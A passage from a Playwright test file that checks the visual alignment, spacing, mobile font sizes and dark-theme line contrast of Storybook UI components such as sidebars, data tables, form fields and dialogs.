    const back = page.getByRole('main').getByLabel('Back to Tasks');
    const column = (await page.locator('main header').boundingBox())!.x;
    expect(Math.abs((await inkLeft(back)) - column)).toBeLessThanOrEqual(4);
    // Pointed at, it is highlighted: that reaches out past the words, as a row's does.
    expect((await back.boundingBox())!.x).toBe(column - 8);
    const menu = page.getByRole('button', { name: 'Open navigation' });
    expect(await menu.count()).toBe(width < 768 ? 1 : 0);
    if (width < 768) {
      expect(Math.abs((await inkLeft(menu)) - column)).toBeLessThanOrEqual(5);
      expect((await menu.boundingBox())!.x).toBeGreaterThanOrEqual(0);
    } else {
      expect((await words(page.getByRole('heading', { level: 1 }))).left).toBeCloseTo(column, 0);
    }
  });
}

test("components-sidebar--no-toggle: the back link's arrow starts where the items' words do", async ({ page }) => {
  await page.goto('/iframe.html?id=components-sidebar--no-toggle&viewMode=story');
  const back = page.getByRole('button', { name: 'Back to Workspace' });
  const item = page.getByRole('button', { name: 'Skills' });
  expect(Math.abs((await inkLeft(back)) - (await words(item)).left)).toBeLessThanOrEqual(2);
  // And so do their highlights.
  expect((await back.boundingBox())!.x).toBe((await item.boundingBox())!.x);
});

for (const [story, width] of [
  ['ready', 800],
  ['ready', 390],
] as const) {
  test(`components-datatable--${story} at ${width}px starts and ends where its caption does`, async ({ page }) => {
    await page.setViewportSize({ width, height: 600 });
    await page.goto(`/iframe.html?id=components-datatable--${story}&viewMode=story`);
    const caption = (await page.locator('caption').boundingBox())!;
    for (const row of await page.getByRole('row').all()) {
      const cells = row.getByRole('cell');
      if ((await cells.count()) === 0) continue;
      expect((await words(cells.first())).left).toBeCloseTo(caption.x, 0);
      const button = (await row.getByRole('button').boundingBox())!;
      // Stacked, the button is a line of its own, at the start.
      if (width === 800) expect(button.x + button.width).toBeCloseTo(caption.x + caption.width, 0);
      else expect(button.x).toBeCloseTo(caption.x, 0);
    }
    if (width === 800) expect((await words(page.getByRole('columnheader', { name: 'Subject' }))).left).toBeCloseTo(caption.x, 0);
    // The focus ring reaches 4px out of the button at the end, and the table's scroller doesn't cut it off.
    const clip = await page.getByRole('table').evaluate((t) => {
      const box = t.parentElement!.getBoundingClientRect();
      return { left: box.left, right: box.right, over: t.parentElement!.scrollWidth - t.parentElement!.clientWidth };
    });
    expect(clip.left).toBeCloseTo(caption.x - 4, 0);
    expect(clip.right).toBeCloseTo(caption.x + caption.width + 4, 0);
    expect(clip.over).toBeLessThanOrEqual(0);
  });
}

test('components-markdown--table starts where the paragraph above it does', async ({ page }) => {
  await page.goto('/iframe.html?id=components-markdown--table&viewMode=story');
  const paragraph = await words(page.locator('#storybook-root p').first());
  const cells = page.getByRole('row').first().getByRole('columnheader');
  expect((await words(cells.first())).left).toBeCloseTo(paragraph.left, 0);
});

test('components-section--with-mark: a mark and the words after it share a line, 8px apart', async ({ page }) => {
  // The app's own styles draw an SVG as a block of its own; the title has to win over that.
  await page.goto('/iframe.html?id=components-section--with-mark&viewMode=story');
  await page.addStyleTag({ content: 'svg { display: block; }' });
  for (const name of ['Needs you 2', 'Steps']) {
    const heading = page.getByRole('heading', { name });
    const mark = (await heading.locator('svg').boundingBox())!;
    const text = await heading.evaluate((h) => {
      const range = document.createRange();
      range.selectNode([...h.childNodes].find((n) => n.nodeType === Node.TEXT_NODE && n.textContent!.trim() !== '')!);
      const { left, top, bottom } = range.getBoundingClientRect();
      return { left, top, bottom };
    });
    expect(text.left - (mark.x + mark.width), name).toBeCloseTo(8, 0);
    const middle = mark.y + mark.height / 2;
    expect(middle, name).toBeGreaterThan(text.top);
    expect(middle, name).toBeLessThan(text.bottom);
  }
});

// ---- Room above a title. ----

test('components-section--room-above: a title has 24px or more above it, whatever column it is in, and less below', async ({ page }) => {
  await page.goto('/iframe.html?id=components-section--room-above&viewMode=story');
  const headings = page.getByRole('heading');
  await expect(headings).toHaveCount(7);
  for (const heading of await headings.all()) {
    const { above, below, name } = await heading.evaluate((h) => {
      const section = h.closest('section')!;
      const before = section.previousElementSibling!.getBoundingClientRect();
      const box = h.getBoundingClientRect();
      const after = [...section.querySelectorAll('p')][0]!.getBoundingClientRect();
      return { above: box.top - before.bottom, below: after.top - box.bottom, name: h.textContent! };
    });
    expect(above, name).toBeGreaterThanOrEqual(24);
    expect(above, name).toBeGreaterThanOrEqual(2 * below);
  }
});

test("components-settingspage--two-sections: the first title has 24px or more under the page's own lines", async ({ page }) => {
  await page.goto('/iframe.html?id=components-settingspage--two-sections&viewMode=story');
  const gap = await page.locator('main header').evaluate((header) => {
    const last = [...header.querySelectorAll('h1, p')].at(-1)!.getBoundingClientRect().bottom;
    return document.querySelector('main h2')!.getBoundingClientRect().top - last;
  });
  expect(gap).toBeGreaterThanOrEqual(24);
});

// ---- iPhones zoom the page into a focused field whose text is under 16px. ----

for (const story of [
  'textfield--default',
  'textfield--code',
  'textarea--default',
  'textarea--code',
  'select--default',
  'combobox--closed',
  'combobox--remote-search-with-notice',
  'composer--default',
]) {
  test(`components-${story}: the text of a field is 16px on a phone, and body size on a wide window`, async ({ page }) => {
    for (const [width, size] of [
      [390, '16px'],
      [800, '13px'],
    ] as const) {
      await page.setViewportSize({ width, height: 700 });
      await page.goto(`/iframe.html?id=components-${story}&viewMode=story`);
      await page.locator('#storybook-root > *').first().waitFor();
      const fields = page.locator('input, textarea, select, [role="combobox"]');
      await fields.first().waitFor();
      const sizes = await fields.evaluateAll((all) => all.map((el) => getComputedStyle(el).fontSize));
      expect([...new Set(sizes)], `${width}px`).toEqual([size]);
    }
  });
}

// ---- A line has to show on what it is drawn on: dialogs are lighter than the page in the dark theme. ----

test('a line in a dialog can be seen, in both themes', async ({ page }) => {
  // How far a line's lightness is from the dialog's own: 0 is the same colour, 1 is black on white.
  const contrast = (line: Locator, side: 'borderTopColor' | 'borderLeftColor') =>
    line.evaluate((el, at) => {
      const lightness = (colour: string) => {
        const [r, g, b] = colour.match(/[\d.]+/g)!.map(Number);
        return (Math.max(r!, g!, b!) + Math.min(r!, g!, b!)) / 510;
      };
      return Math.abs(lightness(getComputedStyle(el)[at]) - lightness(getComputedStyle(el.closest('[role="dialog"]')!).backgroundColor));
    }, side);
  for (const theme of ['light', 'dark']) {
    const open = (story: string) => page.goto(`/iframe.html?id=components-formdialog--${story}&viewMode=story&globals=theme:${theme}`);
    const dialog = page.getByRole('dialog');
    // The page's own line is 9 points off the page in the dark theme, and 10 in the light one.
    await open('with-divider');
    expect.soft(await contrast(dialog.getByRole('separator'), 'borderTopColor'), `a divider, ${theme}`).toBeGreaterThan(0.05);
    await open('with-markdown');
    expect.soft(await contrast(dialog.getByRole('separator'), 'borderTopColor'), `a rule, ${theme}`).toBeGreaterThan(0.05);
    expect.soft(await contrast(dialog.locator('blockquote'), 'borderLeftColor'), `a quote's mark, ${theme}`).toBeGreaterThan(0.05);
  }
});

// ---- More of lining up: a menu inside a page, and what is under a side panel's title. ----

test("components-settingspage--with-section-nav: the menu's icons start where the page's title does", async ({ page }) => {
  await page.setViewportSize({ width: 1440, height: 900 });
  await page.goto('/iframe.html?id=components-settingspage--with-section-nav&viewMode=story');
  const title = await words(page.getByRole('heading', { level: 1 }));
  const item = page.getByRole('navigation', { name: 'Agent settings sections' }).getByRole('button').first();
  expect((await item.locator('svg').boundingBox())!.x).toBeCloseTo(title.left, 0);
  // Its highlight reaches out past them, as a row's does.
  expect((await item.boundingBox())!.x).toBeCloseTo(title.left - 8, 0);
});

test("components-workspacepage--aside-sheet: a side panel's title starts where its content does", async ({ page }) => {
  await page.goto('/iframe.html?id=components-workspacepage--aside-sheet&viewMode=story');
  const panel = page.getByRole('dialog', { name: 'Memory panel' });
  // The first heading is the dialog's own name, hidden.
  const title = await words(panel.getByRole('heading', { name: 'Memory' }).last());
  expect(title.left).toBeCloseTo((await words(panel.getByText('Revenue is reported'))).left, 0);
});
